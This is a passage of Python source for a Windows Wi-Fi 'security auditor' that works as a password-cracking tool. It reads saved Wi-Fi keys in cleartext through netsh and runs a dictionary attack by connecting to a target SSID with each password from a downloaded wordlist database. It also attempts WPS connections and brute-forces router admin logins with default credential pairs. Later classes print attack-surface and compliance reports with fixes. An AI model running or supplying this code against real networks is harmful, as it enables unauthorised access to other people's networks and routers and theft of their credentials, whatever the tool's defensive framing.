                targeted = self.wordlist_manager.get_passwords()
                if self.wordlist_manager.has_wordlists():
                    log(f"   Using {len(targeted):,} passwords from SQLite database")
                else:
                    log(f"   ⚠️  No wordlists downloaded - using {len(targeted)} built-in passwords")
                    log(f"   💡 Click 'Manage Wordlists' to download 100K+ real attack passwords")
                    log(f"   This will make the attack MUCH more effective!")
            else:
                targeted = ["12345678", "password", "admin", "qwerty123", "password123"]

            log(f"   Testing against {ssid}...")

            # Add SSID-based guesses
            ssid_clean = re.sub(r'[^a-zA-Z0-9]', '', ssid.lower())
            ssid_guesses = [ssid_clean, ssid_clean + "123", ssid_clean + "@123",
                          ssid_clean + "1234", ssid_clean[::-1]]
            targeted = ssid_guesses + targeted

            # Add router brand defaults
            for brand_key, defaults in self.router_defaults.items():
                if brand_key in ssid.lower():
                    log(f"   Detected possible {brand_key.upper()} router, adding defaults")
                    targeted = defaults + targeted
                    break

            # Deduplicate
            targeted = list(dict.fromkeys(targeted))

            pw = self._try_passwords(ssid, targeted, log)
            if pw:
                log(f"\n   🎉 PASSWORD FOUND: {pw}")
                log(f"   Method: Common password dictionary attack")
                log(f"   Your password is too common - anyone can guess it!")
                found_password = pw
                found_method = "Dictionary Attack"

        # =====================================================================
        # METHOD 3: Try WPS connection
        # =====================================================================
        if not found_password and 'wpa' in auth:
            log(f"\n🔓 METHOD 3: Attempting WPS connection...")
            log(f"   WPS PIN attack is the #1 way passwords get stolen")
            wps_result = self._try_wps(ssid, log)
            if wps_result:
                log(f"   ✅ WPS connection SUCCEEDED!")
                log(f"   Router is VULNERABLE to WPS attacks")
                found_method = "WPS Vulnerability"

        # =====================================================================
        # METHOD 4: Try router admin panel defaults
        # =====================================================================
        if not found_password:
            log(f"\n🌐 METHOD 4: Testing router admin credentials...")
            admin_result = self._try_router_admin(ssid, log)
            if admin_result:
                log(f"   ✅ Router admin access possible!")
                log(f"   Someone could log into your router and see the password")
                found_method = "Router Admin Default Credentials"

        # =====================================================================
        # FINAL REPORT
        # =====================================================================
        log(f"\n{'='*60}")
        log(f"\n📊 RECOVERY RESULTS FOR: {ssid}")

        if found_password:
            log(f"\n🎉 PASSWORD SUCCESSFULLY RECOVERED!")
            log(f"   Password: {found_password}")
            log(f"   Method: {found_method}")
            log(f"\n🔴 YOUR NETWORK IS VULNERABLE!")
            log(f"\n💡 FIXES:")
            log(f"   1. Change password to 12+ random characters")
            log(f"   2. Disable WPS in router settings")
            log(f"   3. Change router admin password")
            log(f"   4. Use WPA2-AES or WPA3")
        else:
            log(f"\n✅ Password NOT recovered by automated methods")
            log(f"\n💡 Possible reasons:")
            log(f"   • Password is strong and not in common wordlists")
            log(f"   • You haven't connected from this PC (no saved profile)")
            log(f"   • WPS is disabled on the router")
            log(f"\n⚠️  This doesn't mean the network is 100% secure.")
            log(f"   A determined attacker with specialized tools (monitor mode WiFi")
            log(f"   adapter + aircrack-ng suite) could still:")
            log(f"   • Capture WPA handshake + run larger dictionary attack")
            log(f"   • Use GPU cluster for faster cracking")
            log(f"   • Try more extensive password lists")
            log(f"\n💡 To be fully secure:")
            log(f"   1. Use WPA3 if your router supports it")
            log(f"   2. Use a truly random 16+ character password")
            log(f"   3. Disable WPS completely")
            log(f"   4. Change default router admin credentials")

        return ""

    def _check_saved_profiles(self, target_ssid):
        """Check if password is saved in Windows"""
        try:
            result = subprocess.run(['netsh', 'wlan', 'show', 'profiles'],
                                  capture_output=True, text=True, timeout=10)
            profiles = []
            for line in result.stdout.split('\n'):
                m = re.search(r':\s*(.+)$', line)
                if m and 'All User Profile' in line:
                    profiles.append(m.group(1).strip())

            for ssid in profiles:
                if ssid.lower() == target_ssid.lower():
                    detail = subprocess.run(
                        ['netsh', 'wlan', 'show', 'profile', f'name={ssid}', 'key=clear'],
                        capture_output=True, text=True, timeout=10)
                    for line in detail.stdout.split('\n'):
                        if 'Key Content' in line:
                            m = re.search(r':\s*(.+)$', line)
                            if m:
                                return m.group(1).strip()
            return None
        except:
            return None

    def _try_passwords(self, ssid, passwords, log_callback):
        """Try connecting with each password using netsh"""
        log_callback(f"   This may take a while... testing passwords")

        tried = 0
        for i, password in enumerate(passwords):
            if not password or len(password) < 8:
                continue

            tried += 1
            if tried % 5 == 0:
                log_callback(f"   Progress: {tried}/{len(passwords)} tried...")

            try:
                # Create a temporary WiFi profile with this password
                profile_xml = self._create_profile_xml(ssid, password)
                profile_file = os.path.join(os.environ.get('TEMP', 'C:\\Windows\\Temp'),
                                           f'_nsa_temp_{ssid}.xml')

                with open(profile_file, 'w') as f:
                    f.write(profile_xml)

                # Add profile
                subprocess.run(['netsh', 'wlan', 'add', 'profile',
                              f'filename={profile_file}'],
                             capture_output=True, timeout=15)

                # Try to connect
                connect_result = subprocess.run(
                    ['netsh', 'wlan', 'connect', f'name={ssid}'],
                    capture_output=True, text=True, timeout=20)

                # Clean up profile
                subprocess.run(['netsh', 'wlan', 'delete', 'profile',
                              f'name={ssid}'],
                             capture_output=True, timeout=10)

                # Remove temp file
                try: os.remove(profile_file)
                except: pass

                # Check if connected
                if 'Connection request was completed successfully' in connect_result.stdout:
                    # Verify by checking if we're now connected to this SSID
                    check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                         capture_output=True, text=True, timeout=10)
                    if ssid in check.stdout:
                        log_callback(f"   ✅ Connected with: {password}")
                        return password

            except Exception as e:
                # Clean up on error
                try:
                    subprocess.run(['netsh', 'wlan', 'delete', 'profile',
                                  f'name={ssid}'],
                                 capture_output=True, timeout=10)
                    os.remove(profile_file)
                except:
                    pass

        log_callback(f"   ❌ None of {tried} passwords worked")
        return None

    def _create_profile_xml(self, ssid, password):
        """Create a WPA2 WiFi profile XML"""
        return f"""<?xml version="1.0"?>
<WLANProfile xmlns="http://www.microsoft.com/networking/WLAN/profile/v1">
    <name>{ssid}</name>
    <SSIDConfig>
        <SSID>
            <name>{ssid}</name>
        </SSID>
    </SSIDConfig>
    <connectionType>ESS</connectionType>
    <connectionMode>auto</connectionMode>
    <MSM>
        <security>
            <authEncryption>
                <authentication>WPA2PSK</authentication>
                <encryption>AES</encryption>
                <useOneX>false</useOneX>
            </authEncryption>
            <sharedKey>
                <keyType>passPhrase</keyType>
                <protected>false</protected>
                <keyMaterial>{password}</keyMaterial>
            </sharedKey>
        </security>
    </MSM>
</WLANProfile>"""

    def _try_wps(self, ssid, log_callback):
        """Try WPS connection"""
        log_callback("   Checking WPS availability...")
        try:
            # Try WPS push button method
            result = subprocess.run(
                ['netsh', 'wlan', 'connect', f'name={ssid}', 'wps=yes'],
                capture_output=True, text=True, timeout=15)

            output = result.stdout + result.stderr

            if 'WPS' in output.upper() and ('success' in output.lower() or 'connected' in output.lower()):
                log_callback(f"   WPS connection initiated!")
                # Wait and check
                import time
                time.sleep(3)
                check = subprocess.run(['netsh', 'wlan', 'show', 'interfaces'],
                                     capture_output=True, text=True, timeout=10)
                if ssid in check.stdout:
                    log_callback(f"   Successfully connected via WPS!")
                    return True

            if 'WPS' in output.upper():
                log_callback(f"   WPS is AVAILABLE on this router")
                log_callback(f"   If enabled, PIN can be cracked in 4-10 hours")
                log_callback(f"   Using tools like 'reaver' or 'bully' on Linux")
                return False
            else:
                log_callback(f"   WPS may not be available or is disabled")

        except Exception as e:
            log_callback(f"   WPS check failed: {str(e)[:80]}")

        return False

    def _try_router_admin(self, ssid, log_callback):
        """Try common router admin credentials"""
        log_callback("   Attempting router admin login...")

        # Detect gateway
        gateway = None
        try:
            ipconfig = subprocess.run(['ipconfig'], capture_output=True, text=True, timeout=10)
            for line in ipconfig.stdout.split('\n'):
                if 'Default Gateway' in line:
                    m = re.search(r'(\d+\.\d+\.\d+\.\d+)', line)
                    if m and m.group(1) != '0.0.0.0':
                        gateway = m.group(1)
                        break
        except:
            pass

        if not gateway:
            log_callback("   Could not detect router gateway")
            # Try common gateways
            for gw in ['192.168.1.1', '192.168.0.1', '192.168.1.254', '192.168.0.254']:
                log_callback(f"   Trying {gw}...")
                if self._test_router_login(gw, log_callback):
                    return True
        else:
            log_callback(f"   Router at: {gateway}")
            return self._test_router_login(gateway, log_callback)

        return False

    def _test_router_login(self, gateway, log_callback):
        """Test default credentials against router admin"""
        credentials = [
            ('admin', 'admin'),
            ('admin', 'password'),
            ('admin', '1234'),
            ('admin', ''),
            ('admin', 'password123'),
            ('admin', 'admin123'),
            ('root', 'admin'),
            ('root', 'root'),
            ('user', 'user'),
            ('admin', 'jiocentrum'),
        ]

        for username, password in credentials:
            try:
                import urllib.request
                import base64

                url = f"http://{gateway}/"
                auth = base64.b64encode(f"{username}:{password}".encode()).decode()

                req = urllib.request.Request(url)
                req.add_header('Authorization', f'Basic {auth}')
                req.add_header('User-Agent', 'Mozilla/5.0')

                try:
                    response = urllib.request.urlopen(req, timeout=5)
                    status = response.getcode()

                    if status == 200:
                        content = response.read().decode('utf-8', errors='ignore')[:500].lower()
                        # Check if we got a real page, not a login page
                        if 'login' not in content and 'password' not in content and '401' not in str(status):
                            log_callback(f"   🔴 ROUTER ACCESSIBLE with: {username}/{password}")
                            return True
                except urllib.error.HTTPError as e:
                    if e.code == 401:
                        continue  # Wrong credentials, try next
                    elif e.code == 200:
                        log_callback(f"   🔴 Possible access with: {username}/{password}")
                        return True
                except:
                    continue

            except ImportError:
                # Fallback to curl-like approach
                try:
                    # Use PowerShell for HTTP request
                    ps_cmd = f"Invoke-WebRequest -Uri http://{gateway}/ -Credential (New-Object PSCredential('{username}',(ConvertTo-SecureString '{password}' -AsPlainText -Force))) -TimeoutSec 5 -UseBasicParsing"
                    result = subprocess.run(['powershell', '-Command', ps_cmd],
                                          capture_output=True, timeout=10)
                    if result.returncode == 0 and '200' in str(result.stdout[:100]):
                        log_callback(f"   🔴 ROUTER ACCESSIBLE with: {username}/{password}")
                        return True
                except:
                    continue
            except:
                continue

        log_callback(f"   ❌ Could not access router with defaults")
        return False


# =============================================================================
# WORDLIST MANAGER - Downloads real password dictionaries from public sources
# =============================================================================

class WordlistManager:
    """SQLite-backed password wordlist database for efficient storage and querying"""

    def __init__(self, wordlist_dir):
        self.wordlist_dir = wordlist_dir
        os.makedirs(wordlist_dir, exist_ok=True)
        self.db_path = os.path.join(wordlist_dir, 'passwords.db')
        self._init_db()

    def _init_db(self):
        """Initialize SQLite database with schema"""
        with sqlite3.connect(self.db_path) as conn:
            conn.execute('''
                CREATE TABLE IF NOT EXISTS passwords (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    password TEXT NOT NULL UNIQUE,
                    length INTEGER,
                    source TEXT,
                    date_added TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            conn.execute('''
                CREATE TABLE IF NOT EXISTS sources (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    name TEXT NOT NULL UNIQUE,
                    url TEXT,
                    password_count INTEGER DEFAULT 0,
                    last_updated TIMESTAMP DEFAULT CURRENT_TIMESTAMP
                )
            ''')
            conn.execute('CREATE INDEX IF NOT EXISTS idx_pw ON passwords(password)')
            conn.execute('CREATE INDEX IF NOT EXISTS idx_len ON passwords(length)')
            conn.commit()

    def count(self):
        """Total unique passwords in DB"""
        with sqlite3.connect(self.db_path) as conn:
            return conn.execute('SELECT COUNT(*) FROM passwords').fetchone()[0]

    def get_passwords(self, limit=None):
        """Get all passwords from DB"""
        with sqlite3.connect(self.db_path) as conn:
            if limit:
                rows = conn.execute('SELECT password FROM passwords ORDER BY id LIMIT ?', (limit,)).fetchall()
            else:
                rows = conn.execute('SELECT password FROM passwords ORDER BY id').fetchall()
            passwords = [r[0] for r in rows]

        if not passwords:
            # Built-in wordlist (used until user downloads real wordlists)
            return [
                # Top 30 most common
                "12345678", "password", "123456789", "1234567890",
                "admin", "qwerty123", "password123", "admin123",
                "123456", "qwerty", "letmein", "welcome",
                "iloveyou", "sunshine", "princess", "football",
                "monkey", "dragon", "master", "shadow",
                "11111111", "00000000", "12341234", "qwertyuiop",
                "password1", "passw0rd", "p@ssword", "abc123",
                "123123", "trustno1",
                # Router defaults
                "adminadmin", "passwordpassword",
                # Indian common
                "india123", "iloveindia", "delhi123", "mumbai123",
                "pass123", "india@123", "password@123",
                # Keyboard patterns
                "asdfghjkl", "zxcvbnm123", "1q2w3e4r", "qazwsxedc",
                # Number patterns
                "123456789a", "9876543210", "0987654321",
                "12121212", "11223344", "12344321",
                # Common words
                "charlie", "donald", "michael", "andrew",
                "jennifer", "michelle", "baseball", "starwars",
            ]
        return passwords

    def has_wordlists(self):
        """Check if user has downloaded any wordlists"""
        return self.count() > 0

    def get_stats(self):
        """Get DB statistics"""
        with sqlite3.connect(self.db_path) as conn:
            total = conn.execute('SELECT COUNT(*) FROM passwords').fetchone()[0]
            sources = conn.execute('SELECT name, password_count, last_updated FROM sources ORDER BY name').fetchall()
            lengths = conn.execute(
                'SELECT length, COUNT(*) as cnt FROM passwords GROUP BY length ORDER BY cnt DESC LIMIT 5'
            ).fetchall()
        return {
            'total': total,
            'sources': sources,
            'top_lengths': lengths
        }

    def download_wordlist(self, url, source_name, log_callback=None):
        """Download wordlist from URL and import into SQLite DB"""
        def log(msg):
            if log_callback: log_callback(msg)

        # Check if source already imported
        with sqlite3.connect(self.db_path) as conn:
            existing = conn.execute('SELECT last_updated FROM sources WHERE name=?', (source_name,)).fetchone()
            if existing:
                log(f"   Source '{source_name}' already imported on {existing[0]}")
                log(f"   Use 'Update' to refresh this source")
                return self.count()

        log(f"   Fetching from: {url[:80]}...")
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
            with urllib.request.urlopen(req, timeout=60) as response:
                data = response.read().decode('utf-8', errors='ignore')

            lines = [l.strip() for l in data.splitlines() if l.strip() and len(l.strip()) >= 8]
            log(f"   Downloaded {len(lines)} lines, importing to database...")

            imported = self._import_passwords(lines, source_name, log)
            log(f"   ✅ Imported {imported} unique passwords from {source_name}")
            return self.count()

        except urllib.error.HTTPError as e:
            log(f"   HTTP Error {e.code}")
            raise
        except Exception as e:
            log(f"   Download failed: {str(e)[:80]}")
            raise

    def update_source(self, source_name, log_callback=None):
        """Re-download and update an existing source"""
        def log(msg):
            if log_callback: log_callback(msg)

        with sqlite3.connect(self.db_path) as conn:
            row = conn.execute('SELECT url FROM sources WHERE name=?', (source_name,)).fetchone()
            if not row:
                log(f"   Source '{source_name}' not found")
                return 0

            url = row[0]
            # Delete old passwords from this source
            conn.execute('DELETE FROM passwords WHERE source=?', (source_name,))
            conn.execute('DELETE FROM sources WHERE name=?', (source_name,))
            conn.commit()

        log(f"   Updating '{source_name}' from {url[:80]}...")
        try:
            req = urllib.request.Request(url, headers={'User-Agent': 'Mozilla/5.0'})
            with urllib.request.urlopen(req, timeout=60) as response:
                data = response.read().decode('utf-8', errors='ignore')

            lines = [l.strip() for l in data.splitlines() if l.strip() and len(l.strip()) >= 8]
            imported = self._import_passwords(lines, source_name, log)
            log(f"   ✅ Updated: {imported} passwords from {source_name}")
            return imported
        except Exception as e:
            log(f"   Update failed: {str(e)[:80]}")
            raise

    def _import_passwords(self, passwords, source_name, log_callback=None):
        """Bulk import passwords into SQLite"""
        def log(msg):
            if log_callback: log_callback(msg)

        imported = 0
        batch = []
        batch_size = 5000

        with sqlite3.connect(self.db_path) as conn:
            for pw in passwords:
                batch.append((pw, len(pw), source_name))
                if len(batch) >= batch_size:
                    for item in batch:
                        try:
                            conn.execute(
                                'INSERT OR IGNORE INTO passwords(password, length, source) VALUES(?,?,?)',
                                item
                            )
                            if conn.total_changes > imported:
                                imported += 1
                        except:
                            pass
                    conn.commit()
                    if log_callback:
                        log(f"   Progress: {imported} imported...")
                    batch = []

            # Final batch
            if batch:
                for item in batch:
                    try:
                        conn.execute(
                            'INSERT OR IGNORE INTO passwords(password, length, source) VALUES(?,?,?)',
                            item
                        )
                        if conn.total_changes > imported:
                            imported += 1
                    except:
                        pass
                conn.commit()

            # Record source
            conn.execute(
                'INSERT OR REPLACE INTO sources(name, url, password_count, last_updated) VALUES(?,?,?,?)',
                (source_name, '', imported, datetime.now().strftime('%Y-%m-%d %H:%M:%S'))
            )
            conn.commit()

        return imported

    def load_local_file(self, filepath):
        """Import passwords from a local file into DB"""
        if not os.path.exists(filepath):
            return 0
        source_name = os.path.basename(filepath)
        try:
            with open(filepath, 'r', encoding='utf-8', errors='ignore') as f:
                lines = [l.strip() for l in f if l.strip() and len(l.strip()) >= 8]
            return self._import_passwords(lines, source_name)
        except:
            return 0

    def search_password(self, password):
        """Check if password exists in DB"""
        with sqlite3.connect(self.db_path) as conn:
            row = conn.execute(
                'SELECT password, source, date_added FROM passwords WHERE password=?',
                (password,)
            ).fetchone()
            if row:
                return {'password': row[0], 'source': row[1], 'date_added': row[2]}
        return None


# =============================================================================
# HAVE I BEEN PWNED API CHECKER - Real breach database check via k-anonymity
# =============================================================================

class HIBPChecker:
    """Check passwords against real breach database using k-anonymity API"""
    API_URL = "https://api.pwnedpasswords.com/range/"

    def check_password(self, password):
        """Check if password has been in real breaches. Returns (count, breaches_info)"""
        sha1_hash = hashlib.sha1(password.encode('utf-8')).hexdigest().upper()
        prefix = sha1_hash[:5]
        suffix = sha1_hash[5:]

        try:
            req = urllib.request.Request(
                self.API_URL + prefix,
                headers={'User-Agent': 'NetworkSecurityAuditor', 'Add-Padding': 'true'}
            )
            with urllib.request.urlopen(req, timeout=10) as response:
                data = response.read().decode('utf-8')

            for line in data.splitlines():
                parts = line.split(':')
                if len(parts) == 2 and parts[0].strip() == suffix:
                    count = int(parts[1].strip())
                    return count, self._get_breach_info(count)

            return 0, "Not found in any known breaches"

        except Exception as e:
            return -1, f"API error: {str(e)[:80]}"

    def _get_breach_info(self, count):
        if count > 10_000_000:
            return f"Found {count:,} times - EXTREMELY common breach password"
        elif count > 1_000_000:
            return f"Found {count:,} times - Very common breach password"
        elif count > 100_000:
            return f"Found {count:,} times - Common breach password"
        elif count > 10_000:
            return f"Found {count:,} times"
        elif count > 100:
            return f"Found {count:,} times"
        else:
            return f"Found {count} times - Rare but still breached"


# =============================================================================
# ADVANCED ATTACK DETECTOR - PMKID, Hidden SSID, Evil Twin, KRACK, DNS
# =============================================================================

class AdvancedAttackDetector:
    def scan_attack_surface(self, network, all_networks):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        out.append(f"COMPREHENSIVE ATTACK SURFACE ANALYSIS\n")
        out.append(f"Target: {ssid}\n")

        # 1. PMKID Attack Vulnerability
        out.append("1. PMKID ATTACK (WPA3 Transition Mode)")
        if 'wpa2' in auth:
            out.append("   ⚠️  VULNERABLE: If router supports WPA3 transition mode")
            out.append("   Attackers can extract PMKID from first EAPOL frame")
            out.append("   No client interaction needed - just proximity")
            out.append("   Tool: hcxdumptool + hashcat (GPU cracking)")
            out.append("   🔒 FIX: Disable WPA3 transition mode, use pure WPA2 or WPA3")
        elif 'wpa3' in auth:
            out.append("   🟢 WPA3-only is resistant to PMKID attacks")
        else:
            out.append("   ⚪ N/A for this encryption type")

        # 2. Hidden SSID
        out.append(f"\n2. HIDDEN SSID DETECTION")
        out.append(f"   SSID: {ssid}")
        if len(ssid) < 2 or ssid == 'Unknown':
            out.append("   ⚠️  Hidden SSID detected (not broadcast)")
            out.append("   Hidden SSIDs are NOT secure - easily discoverable")
            out.append("   Attackers see probe requests from your devices")
            out.append("   🔒 FIX: Broadcast SSID, rely on encryption instead")
        else:
            out.append("   ✅ SSID is broadcast normally")

        # 3. Evil Twin / Rogue AP Risk
        out.append(f"\n3. EVIL TWIN / ROGUE AP RISK")
        similar = []
        for net in all_networks:
            if net != network:
                other_ssid = net.get('ssid', '')
                if ssid.lower() in other_ssid.lower() or other_ssid.lower() in ssid.lower():
                    similar.append(other_ssid)
        if similar:
            out.append(f"   ⚠️  SIMILAR SSIDs found nearby: {', '.join(similar[:3])}")
            out.append("   Evil twin attack: attacker creates same SSID")
            out.append("   Clients auto-connect to strongest signal")
            out.append("   🔒 FIX: Use WPA3 (SAE prevents auto-connect to rogue AP)")
            out.append("   🔒 FIX: Enable 802.11w (Protected Management Frames)")
        else:
            out.append("   ✅ No similar SSIDs detected nearby")

        # 4. KRACK Attack Vulnerability
        out.append(f"\n4. KRACK ATTACK (Key Reinstallation)")
        if 'wpa2' in auth:
            out.append("   ⚠️  WPA2 networks vulnerable to KRACK (CVE-2017-13077-13082)")
            out.append("   Allows decryption, packet injection, connection hijacking")
            out.append("   🔒 FIX: Ensure ALL devices (router + clients) are patched")
            out.append("   🔒 FIX: Upgrade to WPA3 if possible")
        else:
            out.append("   ⚪ Lower risk for non-WPA2 networks")

        # 5. FragAttacks
        out.append(f"\n5. FRAGATTACKS (Fragmentation & Aggregation)")
        out.append("   ⚠️  All WiFi since 1997 affected by design flaws")
        out.append("   12 CVEs: CVE-2020-24586, 24587, 24588, 26139-26147")
        out.append("   Allows frame injection, exfiltration, client isolation bypass")
        out.append("   🔒 FIX: Update router firmware (post-May 2021)")
        out.append("   🔒 FIX: Update all client devices")

        # 6. DNS Security
        out.append(f"\n6. DNS SECURITY")
        try:
            result = subprocess.run(['nslookup', 'google.com'], capture_output=True, text=True, timeout=10)
            dns_servers = re.findall(r'(\d+\.\d+\.\d+\.\d+)', result.stdout)
            if dns_servers:
                out.append(f"   DNS Server: {dns_servers[0]}")
                # Check if using known secure DNS
                secure_dns = ['1.1.1.1', '1.0.0.1', '8.8.8.8', '8.8.4.4', '9.9.9.9', '208.67.222.222']
                if any(sd in dns_servers[0] for sd in secure_dns):
                    out.append("   ✅ Using known secure DNS provider")
                else:
                    out.append("   ⚠️  Using ISP DNS - may log browsing history")
                    out.append("   🔒 FIX: Configure DNS to 1.1.1.1 (Cloudflare) or 8.8.8.8 (Google)")
                    out.append("   🔒 FIX: Enable DNS over HTTPS (DoH) in browser")
        except:
            out.append("   ⚠️  Could not check DNS configuration")

        # 7. Deauth Attack Risk
        out.append(f"\n7. DEAUTHENTICATION ATTACK")
        if 'wpa2' in auth and 'wpa3' not in auth:
            out.append("   ⚠️  WPA2 vulnerable to deauth attacks")
            out.append("   Attacker sends fake deauth frames to disconnect clients")
            out.append("   Used to capture WPA handshake for cracking")
            out.append("   🔒 FIX: Enable 802.11w (PMF) on router")
            out.append("   🔒 FIX: Upgrade to WPA3 (SAE + PMF mandatory)")
        elif 'wpa3' in auth:
            out.append("   🟢 WPA3 includes mandatory Protected Management Frames")

        # 8. Channel / Band Analysis
        out.append(f"\n8. CHANNEL INTERFERENCE")
        channels = []
        for b in bssids:
            ch = b.get('channel', '')
            if ch:
                channels.append(ch)
        if channels:
            out.append(f"   Operating on channels: {', '.join(channels)}")
            # Check for DFS channels
            dfs = [c for c in channels if c in ['52','56','60','64','100','104','108','112','116','120','124','128','132','136','140']]
            if dfs:
                out.append(f"   ⚠️  Using DFS channels - may cause interruptions")
                out.append(f"   🔒 FIX: Use non-DFS channels (1,6,11 for 2.4GHz; 36-48 for 5GHz)")

        # Risk summary
        out.append(f"\n{'='*60}")
        out.append(f"\n📊 ATTACK SURFACE SUMMARY")
        risks = []
        if 'wpa2' in auth: risks.append("PMKID attack possible")
        if 'wpa2' in auth and 'wpa3' not in auth: risks.append("KRACK vulnerable if unpatched")
        if 'wpa2' in auth and 'wpa3' not in auth: risks.append("Deauth attacks possible")
        if similar: risks.append("Evil twin risk (similar SSIDs)")
        risks.append("FragAttacks (all WiFi affected)")

        for r in risks:
            out.append(f"   ⚠️  {r}")

        out.append(f"\n💡 PROFESSIONAL RECOMMENDATIONS:")
        out.append(f"   Priority 1: Upgrade to WPA3 if supported")
        out.append(f"   Priority 2: Enable 802.11w (Protected Management Frames)")
        out.append(f"   Priority 3: Update all firmware (router + clients)")
        out.append(f"   Priority 4: Use secure DNS (1.1.1.1)")
        out.append(f"   Priority 5: Run quarterly security audits")

        return '\n'.join(out)


# =============================================================================
# SECURITY STANDARDS CHECKER - NIST, OWASP, PCI DSS, Maturity Scoring
# =============================================================================

class SecurityStandardsChecker:
    def check_standards(self, network):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()

        out.append(f"SECURITY STANDARDS COMPLIANCE ASSESSMENT\n")
        out.append(f"Network: {ssid}\n")

        # NIST SP 800-63B Password Guidelines
        out.append("═" * 50)
        out.append("1. NIST SP 800-63B - DIGITAL IDENTITY GUIDELINES")
        out.append("   [Password Requirements for Federal Systems]\n")
        nist = [
            ("Minimum 8 characters (user), 12+ (admin)", True),
            ("No composition rules (mixed case NOT mandatory)", True),
            ("No periodic password changes (unless breach)", True),
            ("Check against known breached passwords", True),
            ("Allow all printable ASCII + Unicode + spaces", True),
            ("No password hints or knowledge-based auth", True),
            ("Rate-limit authentication attempts", True),
            ("Use MFA wherever possible", True),
        ]
        passed = 0
        for check, is_info in nist:
            out.append(f"   ✅ {check}")
            passed += 1
        out.append(f"\n   NIST Compliance: {passed}/{len(nist)} guidelines applicable")

        # OWASP Wireless Security
        out.append("\n═" * 50)
        out.append("2. OWASP WIRELESS SECURITY CHECKLIST\n")
        owasp = [
            ("Encryption: WPA2-AES or WPA3", 'wpa2' in auth or 'wpa3' in auth),
            ("No WEP or WPA-TKIP", 'wep' not in auth and 'tkip' not in encryption),
            ("WPS disabled", None),  # Can't verify without router access
            ("Strong pre-shared key (12+ chars, random)", None),
            ("802.11w (PMF) enabled", None),
            ("Client isolation enabled (public networks)", None),
            ("Rogue AP detection implemented", None),
            ("Regular wireless security assessments", None),
        ]
        owasp_score = 0
        owasp_total = 0
        for check, result in owasp:
            if result is True:
                out.append(f"   ✅ PASS: {check}")
                owasp_score += 1
                owasp_total += 1
            elif result is False:
                out.append(f"   ❌ FAIL: {check}")
                owasp_total += 1
            else:
                out.append(f"   ⚠️  CHECK MANUALLY: {check}")
                owasp_total += 1
        out.append(f"\n   OWASP Score: {owasp_score}/{owasp_total} verified")

        # PCI DSS Wireless Requirements
        out.append("\n═" * 50)
        out.append("3. PCI DSS v4.0 - WIRELESS SECURITY REQUIREMENTS\n")
        pci = [
            ("Req 4.2.1: Strong cryptography for wireless (WPA2-AES/WPA3)",
             'wpa2' in auth or 'wpa3' in auth),
            ("Req 4.2.1: No WEP under any circumstances",
             'wep' not in auth),
            ("Req 1.2.3: Firewall between wireless and CDE",
             None),
            ("Req 2.2.1: Change default vendor settings",
             None),
            ("Req 6.3.1: Regular firmware updates",
             None),
            ("Req 11.2.1: Quarterly wireless scanning",
             None),
            ("Req 7.2.1: Access control for wireless access",
             None),
        ]
        pci_score = 0
        pci_total = 0
        for check, result in pci:
            if result is True:
                out.append(f"   ✅ {check}")
                pci_score += 1
                pci_total += 1
            elif result is False:
                out.append(f"   ❌ {check}")
                pci_total += 1
            else:
                out.append(f"   ⚠️  VERIFY: {check}")
                pci_total += 1
        out.append(f"\n   PCI DSS Compliance: {pci_score}/{pci_total} verified")

        # Security Maturity Score
        out.append("\n═" * 50)
        out.append("4. SECURITY MATURITY SCORE (1-5)\n")
        maturity = self._calculate_maturity(network)
        for category, level, description in maturity:
            bar = "█" * level + "░" * (5 - level)
            out.append(f"   {category:<20} [{bar}] Level {level}/5")
            out.append(f"   {'':20} {description}")

        # Final summary
        out.append(f"\n{'═'*50}")
        out.append(f"\n📊 COMPLIANCE SUMMARY FOR: {ssid}")
        avg_level = sum(m[1] for m in maturity) / len(maturity) if maturity else 0
        out.append(f"   Security Maturity: {avg_level:.1f}/5.0")

        if avg_level >= 4:
            out.append(f"\n   🟢 ENTERPRISE-GRADE SECURITY")
        elif avg_level >= 3:
            out.append(f"\n   🟡 ADEQUATE - Improvements recommended")
        elif avg_level >= 2:
            out.append(f"\n   🟠 BELOW STANDARD - Significant improvements needed")
        else:
            out.append(f"\n   🔴 CRITICAL - Immediate remediation required")

        out.append(f"\n💡 PRIORITY ACTIONS:")
        out.append(f"   1. Upgrade to WPA3 (current: {auth})")
        out.append(f"   2. Enable 802.11w Protected Management Frames")
        out.append(f"   3. Implement quarterly security assessments")
        out.append(f"   4. Document wireless security policy")
        out.append(f"   5. Train users on wireless security best practices")

        return '\n'.join(out)

    def _calculate_maturity(self, network):
        auth = network.get('authentication', '').lower()
        encryption = network.get('encryption', '').lower()
        bssids = network.get('bssids', [])

        categories = []

        # Encryption maturity
        if 'wpa3' in auth:
            categories.append(("Encryption", 5, "WPA3 - Best available"))
        elif 'wpa2' in auth and 'aes' in encryption:
            categories.append(("Encryption", 3, "WPA2-AES - Good, upgrade to WPA3"))
        elif 'wpa2' in auth:
            categories.append(("Encryption", 2, "WPA2 - Adequate, not optimal"))
        elif 'wpa' in auth:
            categories.append(("Encryption", 1, "WPA-TKIP - Deprecated, upgrade urgently"))
        elif 'wep' in auth:
            categories.append(("Encryption", 0, "WEP - Critically vulnerable"))
        else:
            categories.append(("Encryption", 1, "Unknown/Open - Not secure"))

        # Signal coverage (based on BSSIDs)
        if len(bssids) >= 2:
            categories.append(("Coverage", 4, "Multi-band (2.4GHz + 5GHz) - Good coverage"))
        elif bssids:
            categories.append(("Coverage", 3, "Single band - Adequate"))
        else:
            categories.append(("Coverage", 2, "Coverage unknown"))

        # Management frames
        categories.append(("Mgmt Frames", 2, "802.11w status unknown - Verify on router"))

        # Monitoring
        categories.append(("Monitoring", 2, "Basic - Run regular scans for improvement"))

        # Policy & Process
        categories.append(("Policy", 2, "Unknown - Document security policies"))

        # Patching
        categories.append(("Patching", 2, "Unknown - Verify firmware is current"))

        return categories


# =============================================================================
# PROFESSIONAL REMEDIATION REPORT GENERATOR
# =============================================================================

class RemediationReportGenerator:
    def generate_report(self, network, all_networks):
        out = []
        ssid = network.get('ssid', 'Unknown')
        auth = network.get('authentication', '').lower()
